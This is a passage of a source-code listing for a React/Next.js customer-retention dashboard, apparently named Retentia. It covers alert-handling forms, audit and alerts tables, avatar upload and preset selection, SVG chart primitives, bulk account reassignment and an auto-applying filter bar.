        {status !== "resolved" && <button type="button" className={btn} onClick={() => setMode(mode === "resolve" ? null : "resolve")}>Resolve…</button>}
        {(status === "open" || status === "acknowledged") && <button type="button" className={btn} onClick={() => setMode(mode === "suppress" ? null : "suppress")}>Suppress…</button>}
        {(status === "resolved" || status === "suppressed") && <ActionForm action={reopenAlertAction.bind(null, id)}><Submit className={btn} pendingText="…">Reopen</Submit></ActionForm>}
      </div>
      {mode === "resolve" && (
        <ActionForm action={resolveAlertAction.bind(null, id)} className="w-64 space-y-1.5 rounded-md border border-slate-200 bg-slate-50 p-2">
          <label className="label" htmlFor={`rt-${id}`}>Resolution</label>
          <select id={`rt-${id}`} name="resolution_type" required className="input text-xs" defaultValue="">
            <option value="" disabled>Choose…</option>
            {RESOLUTION_TYPES.map((r) => <option key={r}>{r}</option>)}
          </select>
          <label className="label" htmlFor={`rn-${id}`}>Notes</label>
          <textarea id={`rn-${id}`} name="notes" required rows={2} maxLength={2000} className="input text-xs" placeholder="What was done, or why it is closed" />
          <Submit className="btn-primary text-xs" pendingText="Saving…">Resolve alert</Submit>
        </ActionForm>
      )}
      {mode === "suppress" && (
        <ActionForm action={suppressAlertAction.bind(null, id)} className="w-64 space-y-1.5 rounded-md border border-slate-200 bg-slate-50 p-2">
          <label className="label" htmlFor={`sr-${id}`}>Reason</label>
          <select id={`sr-${id}`} name="reason" required className="input text-xs" defaultValue="">
            <option value="" disabled>Choose…</option>
            {SUPPRESS_REASONS.map((r) => <option key={r}>{r}</option>)}
          </select>
          <label className="label" htmlFor={`sn-${id}`}>Notes</label>
          <textarea id={`sn-${id}`} name="notes" required rows={2} maxLength={2000} className="input text-xs" />
          <label className="label" htmlFor={`su-${id}`}>Suppress until (optional)</label>
          <input id={`su-${id}`} type="date" name="until" className="input text-xs" />
          <p className="text-[11px] text-slate-500">Empty: suppressed until the rule stops firing.</p>
          <Submit className="btn-primary text-xs" pendingText="Saving…">Suppress alert</Submit>
        </ActionForm>
      )}
    </div>
  );
}
```

### components/alerts-table.tsx

58 lines

```tsx
import Link from "next/link";
import { AlertActions } from "./alert-actions";
import { Pill, fmtDate } from "./ui";
import { categoryLabel } from "@/lib/categories";
import { ALERT_STATUS_LABEL, KIND_LABEL, SEVERITY_LABEL, ageDays, type AlertSeverity, type AlertStatus } from "@/lib/alert-shared";
import type { AlertRow } from "@/lib/alerts";

export function SeverityPill({ s }: { s: AlertSeverity }) {
  return <Pill tone={s === "red" ? "rose" : s === "yellow" ? "amber" : "slate"}>{SEVERITY_LABEL[s]}</Pill>;
}

export function AlertStatusPill({ s }: { s: AlertStatus }) {
  return <Pill tone={s === "open" ? "rose" : s === "acknowledged" ? "indigo" : s === "suppressed" ? "slate" : "emerald"}>{ALERT_STATUS_LABEL[s]}</Pill>;
}

const age = (d: number) => (d === 0 ? "today" : `${d} d`);

/** What happened to the alert so far, in one or two short lines. */
function History({ a }: { a: AlertRow }) {
  return (
    <div className="space-y-0.5 text-[11px] text-slate-500">
      <div>Opened {fmtDate(a.opened_at)}</div>
      {a.acknowledged_at && <div>Acknowledged by {a.acknowledged_name ?? "—"}</div>}
      {a.status === "suppressed" && <div>Suppressed by {a.suppressed_name ?? "—"} · {a.suppression_reason}{a.suppressed_until ? ` · until ${fmtDate(a.suppressed_until)}` : " · until it clears"}{a.suppression_notes ? <div className="italic">“{a.suppression_notes}”</div> : null}</div>}
      {a.status === "resolved" && <div>{a.auto_closed ? "Closed automatically" : `Resolved by ${a.resolved_name ?? "—"}`} {fmtDate(a.resolved_at)} · {a.resolution_type}{a.resolution_notes ? <div className="italic">“{a.resolution_notes}”</div> : null}</div>}
    </div>
  );
}

export function AlertsTable({ rows, showAccount = true }: { rows: AlertRow[]; showAccount?: boolean }) {
  return (
    <div className="overflow-x-auto">
      <table className="table">
        <thead><tr>{showAccount && <th>Account</th>}<th>Severity</th><th>Alert</th><th>Recommended action</th>{showAccount && <th>Owner</th>}<th>Age</th><th>Status</th><th>Actions</th></tr></thead>
        <tbody>
          {rows.map((a) => (
            <tr key={a.id} data-alert-id={a.id}>
              {showAccount && <td className="font-medium"><Link className="link" href={`/w/accounts/${a.account_id}`}>{a.account_name}</Link>{a.bu_name && <div className="text-xs font-normal text-slate-400">{a.bu_name}</div>}</td>}
              <td><SeverityPill s={a.severity} /></td>
              <td className="max-w-xs">
                <div className="text-sm font-medium">{a.rule_name}</div>
                <div className="text-xs text-slate-500">{a.kind === "score_drop" ? a.trigger_summary : `IF ${a.trigger_summary}`}</div>
                <div className="mt-0.5 flex flex-wrap gap-1">
                  {a.kind === "score_drop" ? <Pill tone="indigo">{KIND_LABEL.score_drop}</Pill> : <Pill>{categoryLabel(a.category)}</Pill>}
                </div>
              </td>
              <td className="max-w-xs text-xs text-indigo-700">{a.recommendation || <span className="text-slate-400">—</span>}</td>
              {showAccount && <td className="whitespace-nowrap text-xs">{a.owner_name ?? "Unassigned"}</td>}
              <td className="whitespace-nowrap text-xs tabular-nums">{age(ageDays(a.opened_at))}</td>
              <td><AlertStatusPill s={a.status} /><History a={a} /></td>
              <td><AlertActions key={`${a.id}-${a.status}`} id={a.id} status={a.status} compact /></td>
            </tr>
          ))}
        </tbody>
      </table>
    </div>
  );
}
```

### components/audit-table.tsx

42 lines

```tsx
import { fmtDate, Pill, Empty } from "./ui";

export interface AuditRow {
  id: number; scope: string; tenant_name?: string | null; account_name?: string | null; account_id?: number | null;
  actor_email: string; via_impersonation: number; action: string; details: string; created_at: string;
}

function prettyDetails(d: string) {
  if (!d) return "";
  try {
    const o = JSON.parse(d);
    if (typeof o !== "object" || o === null) return String(o);
    return Object.entries(o).map(([k, v]) => `${k}: ${typeof v === "object" ? JSON.stringify(v) : String(v)}`).join(" · ");
  } catch {
    return d;
  }
}

export function AuditTable({ rows, showTenant = false, showAccount = true }: { rows: AuditRow[]; showTenant?: boolean; showAccount?: boolean }) {
  if (rows.length === 0) return <Empty>No audit events yet.</Empty>;
  return (
    <div className="card overflow-x-auto p-0">
      <table className="table">
        <thead>
          <tr><th>When</th><th>Actor</th>{showTenant && <th>Company</th>}{showAccount && <th>Account</th>}<th>Action</th><th>Details</th></tr>
        </thead>
        <tbody>
          {rows.map((r) => (
            <tr key={r.id}>
              <td className="whitespace-nowrap text-xs">{fmtDate(r.created_at)}</td>
              <td className="text-xs">{r.actor_email}{r.via_impersonation ? <div><Pill tone="amber">Super Admin (inspecting)</Pill></div> : null}</td>
              {showTenant && <td className="text-xs">{r.tenant_name ?? "Platform"}</td>}
              {showAccount && <td className="text-xs">{r.account_id ? <a className="link" href={`/w/accounts/${r.account_id}`}>{r.account_name ?? `#${r.account_id}`}</a> : "—"}</td>}
              <td><code className="text-xs">{r.action}</code></td>
              <td className="max-w-xl break-words text-xs text-slate-600">{prettyDetails(r.details)}</td>
            </tr>
          ))}
        </tbody>
      </table>
    </div>
  );
}
```

### components/avatar-picker.tsx

81 lines

```tsx
"use client";
import { useRef, useState, useTransition } from "react";
import { Avatar, announceAvatar } from "./avatar";
import { AVATAR_MAX_BYTES, AVATAR_TYPES, PRESET_AVATARS } from "@/lib/avatars";
import { choosePresetAvatarAction, removeAvatarAction, uploadAvatarAction, type AvatarResult } from "@/app/actions/profile";

/** Profile Photo & Avatar card: upload (JPG/PNG/WebP ≤ 2 MB) or pick a preset. Every choice saves at once. */
export function AvatarPicker({ name, current }: { name: string; current: string | null }) {
  const [url, setUrl] = useState(current);
  const [msg, setMsg] = useState<AvatarResult>(null);
  const [pending, start] = useTransition();
  const fileRef = useRef<HTMLInputElement>(null);

  function apply(next: string | null, run: () => Promise<AvatarResult>) {
    const prev = url;
    setUrl(next); announceAvatar(next); // instant preview, header included
    start(async () => {
      const r = await run();
      setMsg(r);
      if (r?.error) { setUrl(prev); announceAvatar(prev); }
      else if (r && "url" in r) { setUrl(r.url ?? null); announceAvatar(r.url ?? null); }
    });
  }

  function onFile(f: File | undefined) {
    if (!f) return;
    if (!(AVATAR_TYPES as readonly string[]).includes(f.type)) { setMsg({ error: "Only JPG, PNG or WebP images are accepted." }); return; }
    if (f.size > AVATAR_MAX_BYTES) { setMsg({ error: `That image is ${(f.size / 1048576).toFixed(1)} MB; the limit is 2 MB.` }); return; }
    const preview = URL.createObjectURL(f);
    const fd = new FormData();
    fd.set("photo", f);
    apply(preview, () => uploadAvatarAction(fd));
    if (fileRef.current) fileRef.current.value = "";
  }

  return (
    <div className="card">
      <h2 className="h2">Profile photo &amp; avatar</h2>
      <p className="muted mb-4">Shown in the top-right corner of every page. Upload a photo or pick an avatar; changes save immediately.</p>
      <div className="flex flex-wrap items-start gap-6">
        <div className="flex flex-col items-center gap-2">
          <Avatar url={url} name={name} size={96} />
          <span className="text-xs text-slate-500">{pending ? "Saving…" : "Preview"}</span>
        </div>
        <div className="min-w-0 flex-1 space-y-4">
          <div>
            <div className="label">Upload a photo</div>
            <div className="flex flex-wrap items-center gap-2">
              <input ref={fileRef} id="avatar-file" type="file" accept="image/jpeg,image/png,image/webp" className="sr-only" onChange={(e) => onFile(e.target.files?.[0])} />
              <label htmlFor="avatar-file" className="btn-secondary cursor-pointer">Choose image…</label>
              {url && <button type="button" className="btn-ghost text-rose-600" disabled={pending} onClick={() => apply(null, removeAvatarAction)}>Remove photo</button>}
              <span className="text-xs text-slate-500">JPG, PNG or WebP, up to 2 MB.</span>
            </div>
          </div>
          {(["Male", "Female"] as const).map((g) => (
            <div key={g}>
              <div className="label">{g} avatars</div>
              <div className="flex flex-wrap gap-3">
                {PRESET_AVATARS.filter((p) => p.group === g).map((p) => {
                  const on = url === p.url;
                  return (
                    <button
                      key={p.url} type="button" disabled={pending} aria-pressed={on} aria-label={`Use ${p.label}`}
                      onClick={() => apply(p.url, () => choosePresetAvatarAction(p.url))}
                      className={`rounded-full p-0.5 transition hover:scale-105 ${on ? "ring-2 ring-indigo-600 ring-offset-2" : "ring-1 ring-slate-200 hover:ring-indigo-300"}`}
                    >
                      {/* eslint-disable-next-line @next/next/no-img-element */}
                      <img src={p.url} alt="" width={56} height={56} className="h-14 w-14 rounded-full" />
                    </button>
                  );
                })}
              </div>
            </div>
          ))}
        </div>
      </div>
      {msg?.error && <p className="mt-3 text-sm text-rose-600" role="alert">{msg.error}</p>}
      {msg?.ok && <p className="mt-3 text-sm text-emerald-700">{msg.ok}</p>}
    </div>
  );
}
```

### components/avatar.tsx

61 lines

```tsx
"use client";
import { useEffect, useState } from "react";
import { initials } from "@/lib/avatars";

/** Fired by the profile page so every avatar on screen updates the moment a photo is picked. */
export const AVATAR_EVENT = "retentia:avatar";
export function announceAvatar(url: string | null) {
  window.dispatchEvent(new CustomEvent<string | null>(AVATAR_EVENT, { detail: url }));
}

/** Circular photo, or the user's initials when none is set. `live` follows AVATAR_EVENT. */
export function Avatar({ url, name, size = 36, live = false, className = "" }: { url: string | null; name: string; size?: number; live?: boolean; className?: string }) {
  const [src, setSrc] = useState(url);
  useEffect(() => setSrc(url), [url]);
  useEffect(() => {
    if (!live) return;
    const on = (e: Event) => setSrc((e as CustomEvent<string | null>).detail);
    window.addEventListener(AVATAR_EVENT, on);
    return () => window.removeEventListener(AVATAR_EVENT, on);
  }, [live]);
  const style = { width: size, height: size };
  if (src)
    // eslint-disable-next-line @next/next/no-img-element
    return <img src={src} alt={`${name}'s profile photo`} style={style} className={`shrink-0 rounded-full bg-slate-100 object-cover ring-1 ring-slate-200 ${className}`} onError={() => setSrc(null)} />;
  return (
    <span
      style={{ ...style, fontSize: Math.max(11, Math.round(size * 0.38)) }}
      className={`inline-flex shrink-0 items-center justify-center rounded-full bg-indigo-100 font-semibold text-indigo-700 ring-1 ring-indigo-200 ${className}`}
      aria-label={`${name} (no photo)`}
    >
      {initials(name)}
    </span>
  );
}

/** Top-right header avatar: links to My profile; shows a small camera badge while no photo is set. */
export function HeaderAvatar({ url, name, href }: { url: string | null; name: string; href: string | null }) {
  const [has, setHas] = useState(!!url);
  useEffect(() => setHas(!!url), [url]);
  useEffect(() => {
    const on = (e: Event) => setHas(!!(e as CustomEvent<string | null>).detail);
    window.addEventListener(AVATAR_EVENT, on);
    return () => window.removeEventListener(AVATAR_EVENT, on);
  }, []);
  const inner = (
    <span className="relative inline-block">
      <Avatar url={url} name={name} size={36} live />
      {!has && (
        <span className="absolute -bottom-0.5 -right-0.5 flex h-4 w-4 items-center justify-center rounded-full bg-white text-slate-500 shadow ring-1 ring-slate-200" aria-hidden="true">
          <svg viewBox="0 0 16 16" className="h-2.5 w-2.5" fill="currentColor"><path d="M5.5 3 6.4 1.8A1 1 0 0 1 7.2 1.4h1.6a1 1 0 0 1 .8.4L10.5 3H13a1.5 1.5 0 0 1 1.5 1.5v7A1.5 1.5 0 0 1 13 13H3a1.5 1.5 0 0 1-1.5-1.5v-7A1.5 1.5 0 0 1 3 3zM8 11a3 3 0 1 0 0-6 3 3 0 0 0 0 6m0-1.4a1.6 1.6 0 1 1 0-3.2 1.6 1.6 0 0 1 0 3.2"/></svg>
        </span>
      )}
    </span>
  );
  if (!href) return inner;
  return (
    <a href={href} className="rounded-full focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-indigo-500" title={has ? "My profile" : "Add a profile photo"} aria-label={has ? "Open my profile" : "Add a profile photo"}>
      {inner}
    </a>
  );
}
```

### components/BrandLogo.tsx

53 lines

```tsx
// Retentia brand mark: white geometric "R" with an ECG pulse running out of its leg, on #4F46E5.
// Vector redraw of public/R.png (2000 x 2000 px source; coordinates below are in that pixel space).
// The pulse's top peak sits on the R's cap height (y 755) and both troughs sit on its baseline (y 1414).
// The viewBox crops the source's wide margins and centres the mark, so it stays legible at 32 px.
// Keep app/icon.svg and public/brand-logo.svg in step with these paths.

export const BRAND_COLOR = "#4F46E5";
export const BRAND_VIEWBOX = { x: 315, y: 335, size: 1500 };

/** The "R": outer outline plus the bowl's counter (drawn with evenodd). */
export const BRAND_R_PATH =
  "M500 755H680C850 755 917 830 917 940C917 1035 865 1095 785 1122L963 1414H875L714 1139H576V1414H500Z" +
  "M576 821V1075H690C790 1075 840 1030 840 948C840 865 790 821 690 821Z";

/** The tapered ECG pulse: one filled outline, thin at both ends, emerging from the R's leg. */
export const BRAND_PULSE_PATH =
  "M730 1184L960 1144L1049 991L1093 1213L1174 755L1257 1240L1290 1145L1630 1184" +
  "H1318L1244 1414L1173 980L1096 1414L1027 1105L982 1184Z";

type BrandLogoProps = {
  /** Rendered width and height in px. Default 32. */
  size?: number;
  /** Corner radius in px at the rendered size. Default: 6 px at 32 px (Tailwind rounded-md), scaled. */
  radius?: number;
  className?: string;
  /** Accessible name. Pass "" when a visible brand name sits right next to the logo. */
  title?: string;
};

export function BrandLogo({ size = 32, radius, className, title = "Retentia" }: BrandLogoProps) {
  const { x, y, size: vb } = BRAND_VIEWBOX;
  const r = ((radius ?? size * 0.1875) / size) * vb;
  const decorative = title === "";
  return (
    <svg
      xmlns="http://www.w3.org/2000/svg"
      viewBox={`${x} ${y} ${vb} ${vb}`}
      width={size}
      height={size}
      className={["shrink-0", className].filter(Boolean).join(" ")}
      role={decorative ? undefined : "img"}
      aria-hidden={decorative ? true : undefined}
      aria-label={decorative ? undefined : title}
      shapeRendering="geometricPrecision"
    >
      <rect x={x} y={y} width={vb} height={vb} rx={r} fill={BRAND_COLOR} />
      <path d={BRAND_R_PATH} fill="#fff" fillRule="evenodd" />
      <path d={BRAND_PULSE_PATH} fill="#fff" />
    </svg>
  );
}

export default BrandLogo;
```

### components/bulk-reassign.tsx

48 lines

```tsx
"use client";

import { useEffect, useState } from "react";
import { ActionForm, Submit } from "@/components/forms";
import { bulkReassignAccountsAction } from "@/app/actions/accounts";

const FORM = "bulk-reassign";
const boxes = () => Array.from(document.querySelectorAll<HTMLInputElement>(`input[type=checkbox][form="${FORM}"][name="ids"]`));

/** Select several accounts in the list and give them to one owner (restructuring, downsizing). */
export function BulkReassignBar({ owners }: { owners: { id: number; name: string }[] }) {
  const [count, setCount] = useState(0);
  useEffect(() => {
    const update = () => setCount(boxes().filter((b) => b.checked).length);
    document.addEventListener("change", update);
    const f = document.getElementById(FORM);
    const clear = () => { boxes().forEach((b) => (b.checked = false)); update(); };
    f?.addEventListener("reset", clear);
    update();
    return () => { document.removeEventListener("change", update); f?.removeEventListener("reset", clear); };
  }, []);
  return (
    <ActionForm id={FORM} action={bulkReassignAccountsAction} resetOnSuccess className="mb-3 flex flex-wrap items-center gap-2 rounded-md border border-slate-200 bg-white px-3 py-2 text-sm">
      <span className="font-medium text-slate-700" aria-live="polite">{count ? `${count} selected` : "Tick accounts to reassign them together"}</span>
      {count > 0 && (
        <>
          <label htmlFor="bulk-owner" className="sr-only">New owner</label>
          <select id="bulk-owner" name="owner_id" required className="input w-56" defaultValue="">
            <option value="" disabled>New owner…</option>
            {owners.map((o) => <option key={o.id} value={o.id}>{o.name}</option>)}
          </select>
          <label className="flex items-center gap-1.5 text-xs text-slate-600">
            <input type="checkbox" name="cascade_children" value="1" defaultChecked /> Also move their child accounts that had the same owner
          </label>
          <Submit className="btn-primary" pendingText="Reassigning…">Reassign</Submit>
        </>
      )}
    </ActionForm>
  );
}

/** Tick-all for the rows on this page. */
export function SelectAllAccounts() {
  return (
    <input type="checkbox" aria-label="Select all accounts on this page"
      onChange={(e) => { boxes().forEach((b) => (b.checked = e.target.checked)); document.dispatchEvent(new Event("change")); }} />
  );
}
```

### components/charts.tsx

192 lines

```tsx
/**
 * Dependency-free chart primitives rendered on the server as HTML/SVG, so they print cleanly to PDF.
 * Status colours are reserved for health (always paired with a text label); single-series charts
 * use one indigo hue. Every mark carries a native hover tooltip (title) and every chart offers a
 * table view.
 */
import type { Status } from "@/lib/types";
import { STATUS_LABEL } from "@/lib/status";

export type StatusKey = Status | "none";
export const STATUS_KEYS: StatusKey[] = ["green", "yellow", "red", "none"];
export const STATUS_COLOR: Record<StatusKey, string> = { green: "#10b981", yellow: "#f59e0b", red: "#f43f5e", none: "#cbd5e1" };
export const STATUS_NAME: Record<StatusKey, string> = { ...STATUS_LABEL, none: "Not scored" };
export type StatusCounts = Record<StatusKey, number>;
export const emptyCounts = (): StatusCounts => ({ green: 0, yellow: 0, red: 0, none: 0 });
const SERIES = "#6366f1";
const total = (c: StatusCounts) => STATUS_KEYS.reduce((s, k) => s + c[k], 0);
const pct = (n: number, d: number) => (d ? Math.round((n / d) * 100) : 0);

export function Legend({ keys = STATUS_KEYS, counts }: { keys?: StatusKey[]; counts?: StatusCounts }) {
  return (
    <ul className="flex flex-wrap gap-x-4 gap-y-1 text-xs text-slate-600">
      {keys.map((k) => (
        <li key={k} className="flex items-center gap-1.5">
          <span className="h-2.5 w-2.5 rounded-sm" style={{ background: STATUS_COLOR[k] }} aria-hidden="true" />
          {STATUS_NAME[k]}{counts ? <span className="font-semibold text-slate-800">{counts[k]}</span> : null}
        </li>
      ))}
    </ul>
  );
}

export function TableView({ head, rows }: { head: string[]; rows: (string | number)[][] }) {
  return (
    <details className="no-print mt-3 text-xs">
      <summary className="cursor-pointer text-slate-500 hover:text-indigo-600">View as table</summary>
      <table className="table mt-2">
        <thead><tr>{head.map((h, i) => <th key={i} className={i ? "text-right" : ""}>{h}</th>)}</tr></thead>
        <tbody>{rows.map((r, i) => <tr key={i}>{r.map((c, j) => <td key={j} className={j ? "text-right tabular-nums" : ""}>{c}</td>)}</tr>)}</tbody>
      </table>
    </details>
  );
}

/** Donut of health statuses; centre shows the total. */
export function Donut({ counts, size = 180, centerLabel = "accounts" }: { counts: StatusCounts; size?: number; centerLabel?: string }) {
  const n = total(counts);
  const r = 70, stroke = 26, C = 2 * Math.PI * r;
  const gap = n > 1 ? 2 : 0; // 2px surface gap between segments
  let off = 0;
  const segs = STATUS_KEYS.filter((k) => counts[k] > 0).map((k) => {
    const len = (counts[k] / n) * C;
    const s = { k, len: Math.max(0, len - gap), off };
    off += len;
    return s;
  });
  return (
    <svg viewBox="0 0 180 180" width={size} height={size} role="img" aria-label={`Health distribution: ${STATUS_KEYS.map((k) => `${STATUS_NAME[k]} ${counts[k]}`).join(", ")}`}>
      <circle cx="90" cy="90" r={r} fill="none" stroke="#f1f5f9" strokeWidth={stroke} />
      <g transform="rotate(-90 90 90)">
        {segs.map((s) => (
          <circle key={s.k} cx="90" cy="90" r={r} fill="none" stroke={STATUS_COLOR[s.k]} strokeWidth={stroke}
            strokeDasharray={`${s.len} ${C - s.len}`} strokeDashoffset={-s.off}>
            <title>{`${STATUS_NAME[s.k]}: ${counts[s.k]} (${pct(counts[s.k], n)}%)`}</title>
          </circle>
        ))}
      </g>
      <text x="90" y="88" textAnchor="middle" className="fill-slate-900" style={{ fontSize: 30, fontWeight: 600 }}>{n}</text>
      <text x="90" y="110" textAnchor="middle" className="fill-slate-500" style={{ fontSize: 12 }}>{centerLabel}</text>
    </svg>
  );
}

/** One horizontal 100%-stacked bar (e.g. ARR share by status). */
export function ShareBar({ values, format }: { values: StatusCounts; format: (n: number) => string }) {
  const t = total(values);
  return (
    <div>
      <div className="flex h-4 w-full gap-[2px] overflow-hidden rounded">
        {t === 0 ? <div className="h-full w-full bg-slate-100" /> : STATUS_KEYS.filter((k) => values[k] > 0).map((k) => (
          <div key={k} className="h-full first:rounded-l last:rounded-r" style={{ width: `${(values[k] / t) * 100}%`, background: STATUS_COLOR[k] }}
            title={`${STATUS_NAME[k]}: ${format(values[k])} (${pct(values[k], t)}%)`} />
        ))}
      </div>
      <ul className="mt-2 grid grid-cols-2 gap-x-4 gap-y-0.5 text-xs text-slate-600">
        {STATUS_KEYS.filter((k) => values[k] > 0).map((k) => (
          <li key={k} className="flex justify-between gap-2"><span>{STATUS_NAME[k]}</span><span className="font-semibold tabular-nums text-slate-800">{format(values[k])} · {pct(values[k], t)}%</span></li>
        ))}
      </ul>
    </div>
  );
}

/** Horizontal stacked bars by status, one row per category; bar length = row total relative to the largest row. */
export function StackedRows({ rows, href }: { rows: { key: string; label: string; depth?: number; counts: StatusCounts }[]; href?: (key: string) => string | null }) {
  const max = Math.max(1, ...rows.map((r) => total(r.counts)));
  return (
    <div className="space-y-1.5">
      {rows.map((r) => {
        const t = total(r.counts);
        const link = href?.(r.key);
        const label = <span className="truncate" style={{ paddingLeft: (r.depth ?? 0) * 12 }}>{r.depth ? "└ " : ""}{r.label}</span>;
        return (
          <div key={r.key} className="grid grid-cols-[minmax(0,11rem)_1fr_2.5rem] items-center gap-3 text-xs">
            {link ? <a href={link} className="truncate text-slate-700 hover:text-indigo-600 hover:underline" title={`Open ${r.label} accounts`}>{label}</a> : <span className="truncate text-slate-700">{label}</span>}
            <div className="flex h-4 gap-[2px]" style={{ width: `${(t / max) * 100}%` }}>
              {STATUS_KEYS.filter((k) => r.counts[k] > 0).map((k) => (
                <div key={k} className="h-full first:rounded-l last:rounded-r" style={{ flexGrow: r.counts[k], flexBasis: 0, background: STATUS_COLOR[k] }}
                  title={`${r.label} · ${STATUS_NAME[k]}: ${r.counts[k]} of ${t}`} />
              ))}
            </div>
            <span className="text-right font-semibold tabular-nums text-slate-800">{t}</span>
          </div>
        );
      })}
    </div>
  );
}

/** Vertical stacked columns by status (renewal buckets). */
export function StackedColumns({ cols, height = 170 }: { cols: { label: string; counts: StatusCounts; note?: string }[]; height?: number }) {
  const max = Math.max(1, ...cols.map((c) => total(c.counts)));
  return (
    <div className="flex items-end gap-4" style={{ height: height + 44 }}>
      {cols.map((c) => {
        const t = total(c.counts);
        return (
          <div key={c.label} className="flex flex-1 flex-col items-center gap-1">
            <span className="text-sm font-semibold tabular-nums text-slate-800">{t}</span>
            <div className="flex w-full max-w-[72px] flex-col-reverse gap-[2px]" style={{ height: (t / max) * height }}>
              {STATUS_KEYS.filter((k) => c.counts[k] > 0).map((k) => (
                <div key={k} className="w-full last:rounded-t" style={{ flexGrow: c.counts[k], flexBasis: 0, background: STATUS_COLOR[k] }}
                  title={`${c.label} · ${STATUS_NAME[k]}: ${c.counts[k]}`} />
              ))}
            </div>
            <span className="h-px w-full bg-slate-200" aria-hidden="true" />
            <span className="text-xs font-medium text-slate-600">{c.label}</span>
            {c.note && <span className="-mt-1 text-[11px] text-slate-400">{c.note}</span>}
          </div>
        );
      })}
    </div>
  );
}

/** Single-series horizontal bars (counts), value labelled at the bar end. */
export function Bars({ rows, unit = "" }: { rows: { label: string; value: number; sub?: string; note?: string }[]; unit?: string }) {
  const max = Math.max(1, ...rows.map((r) => r.value));
  return (
    <div className="space-y-1.5">
      {rows.map((r) => (
        <div key={r.label} className="grid grid-cols-[minmax(0,12rem)_1fr] items-center gap-3 text-xs">
          <span className="truncate text-slate-700" title={r.sub ? `${r.label} · ${r.sub}` : r.label}>{r.label}</span>
          <div className="flex items-center gap-2">
            <div className="h-3.5 rounded-r" style={{ width: `${(r.value / max) * 85}%`, minWidth: 3, background: SERIES }} title={`${r.label}: ${r.value}${unit}`} />
            <span className="whitespace-nowrap font-semibold tabular-nums text-slate-800">{r.value}{unit}{r.note && <span className="ml-1.5 font-normal text-slate-400">· {r.note}</span>}</span>
          </div>
        </div>
      ))}
    </div>
  );
}

/** Single-series line (e.g. average health score by week). y domain fixed 0–100. */
export function ScoreLine({ points, bands }: { points: { label: string; value: number | null }[]; bands?: { green: number; amber: number } }) {
  const W = 560, H = 160, L = 28, R = 8, T = 10, B = 22;
  const xs = (i: number) => L + (points.length <= 1 ? 0 : (i / (points.length - 1)) * (W - L - R));
  const ys = (v: number) => T + (1 - v / 100) * (H - T - B);
  const pts = points.map((p, i) => (p.value == null ? null : { x: xs(i), y: ys(p.value), ...p }));
  const d = pts.reduce((acc, p, i) => (p ? acc + `${acc && pts[i - 1] ? "L" : "M"}${p.x.toFixed(1)},${p.y.toFixed(1)}` : acc), "");
  return (
    <svg viewBox={`0 0 ${W} ${H}`} className="h-auto w-full" role="img" aria-label="Average health score by week">
      {[0, 50, 100].map((v) => (
        <g key={v}><line x1={L} x2={W - R} y1={ys(v)} y2={ys(v)} stroke="#e2e8f0" strokeWidth="1" /><text x={L - 6} y={ys(v) + 3} textAnchor="end" className="fill-slate-400" style={{ fontSize: 10 }}>{v}</text></g>
      ))}
      {bands && <>
        <line x1={L} x2={W - R} y1={ys(bands.green)} y2={ys(bands.green)} stroke="#10b981" strokeDasharray="3 4" strokeWidth="1" />
        <line x1={L} x2={W - R} y1={ys(bands.amber)} y2={ys(bands.amber)} stroke="#f59e0b" strokeDasharray="3 4" strokeWidth="1" />
      </>}
      <path d={d} fill="none" stroke={SERIES} strokeWidth="2" strokeLinejoin="round" strokeLinecap="round" />
      {pts.map((p, i) => p && (
        <g key={i}>
          <circle cx={p.x} cy={p.y} r="4" fill={SERIES} stroke="#fff" strokeWidth="2" />
          <circle cx={p.x} cy={p.y} r="12" fill="transparent"><title>{`${p.label}: ${p.value}`}</title></circle>
        </g>
      ))}
      {points.map((p, i) => (points.length - 1 - i) % 2 === 0 && (
        <text key={`l${i}`} x={xs(i)} y={H - 6} textAnchor={i === points.length - 1 ? "end" : i === 0 ? "start" : "middle"} className="fill-slate-500" style={{ fontSize: 10 }}>{p.label}</text>
      ))}
    </svg>
  );
}
```

### components/country-select.tsx

18 lines

```tsx
import { COMMON_COUNTRIES, COUNTRIES } from "@/lib/countries";

/** Alphabetical country dropdown (type a letter to jump) with frequent markets pinned on top. */
export function CountrySelect({
  name = "country", defaultValue, className = "input", emptyLabel = "—", id,
}: { name?: string; defaultValue?: string | null; className?: string; emptyLabel?: string; id?: string }) {
  return (
    <select id={id} name={name} defaultValue={defaultValue ?? ""} className={className}>
      <option value="">{emptyLabel}</option>
      <optgroup label="Common markets">
        {COMMON_COUNTRIES.map((c) => <option key={`c-${c.code}`} value={c.name}>{c.name}</option>)}
      </optgroup>
      <optgroup label="All countries (A–Z)">
        {COUNTRIES.map((c) => <option key={c.code} value={c.name}>{c.name}</option>)}
      </optgroup>
    </select>
  );
}
```

### components/filter-bar.tsx

67 lines

```tsx
"use client";

import { useRef, useTransition } from "react";
import { usePathname, useRouter } from "next/navigation";

/**
 * OBS-0014: a filter bar that applies itself. Picking from a dropdown filters at once; typing in a
 * search box filters after a short pause (or on Enter). No Filter / Apply button; a Clear button
 * appears while any filter is set. Filters stay in the URL, so links, Back and refresh keep working.
 */
export function FilterBar({
  children, className = "mb-4 flex flex-wrap items-center gap-2", active, clearHref, delayMs = 450,
}: {
  children: React.ReactNode;
  className?: string;
  /** true while any filter is set (the server knows from searchParams) */
  active: boolean;
  /** where Clear goes; keep here any setting that is not a filter (e.g. a view mode) */
  clearHref: string;
  delayMs?: number;
}) {
  const router = useRouter();
  const pathname = usePathname();
  const form = useRef<HTMLFormElement>(null);
  const timer = useRef<ReturnType<typeof setTimeout> | null>(null);
  const [pending, start] = useTransition();

  const go = (href: string) => start(() => router.replace(href, { scroll: false }));
  const apply = () => {
    if (timer.current) clearTimeout(timer.current);
    if (!form.current) return;
    const q = new URLSearchParams();
    for (const [k, v] of new FormData(form.current)) if (typeof v === "string" && v.trim()) q.set(k, v.trim());
    const s = q.toString();
    go(s ? `${pathname}?${s}` : pathname);
  };
  const clear = () => {
    if (timer.current) clearTimeout(timer.current);
    for (const el of Array.from(form.current?.elements ?? [])) {
      if (el instanceof HTMLSelectElement) el.value = "";
      else if (el instanceof HTMLInputElement && el.type !== "hidden" && el.type !== "submit") el.value = "";
    }
    go(clearHref);
  };

  return (
    <form
      ref={form}
      role="search"
      className={className}
      onSubmit={(e) => { e.preventDefault(); apply(); }}
      onChange={(e) => {
        const el = e.target as HTMLElement;
        if (el instanceof HTMLInputElement && (el.type === "text" || el.type === "search" || el.type === "")) {
          if (timer.current) clearTimeout(timer.current);
          timer.current = setTimeout(apply, delayMs);
        } else apply();
      }}
    >
      {children}
      {/* keeps Enter working in the search box; not shown */}
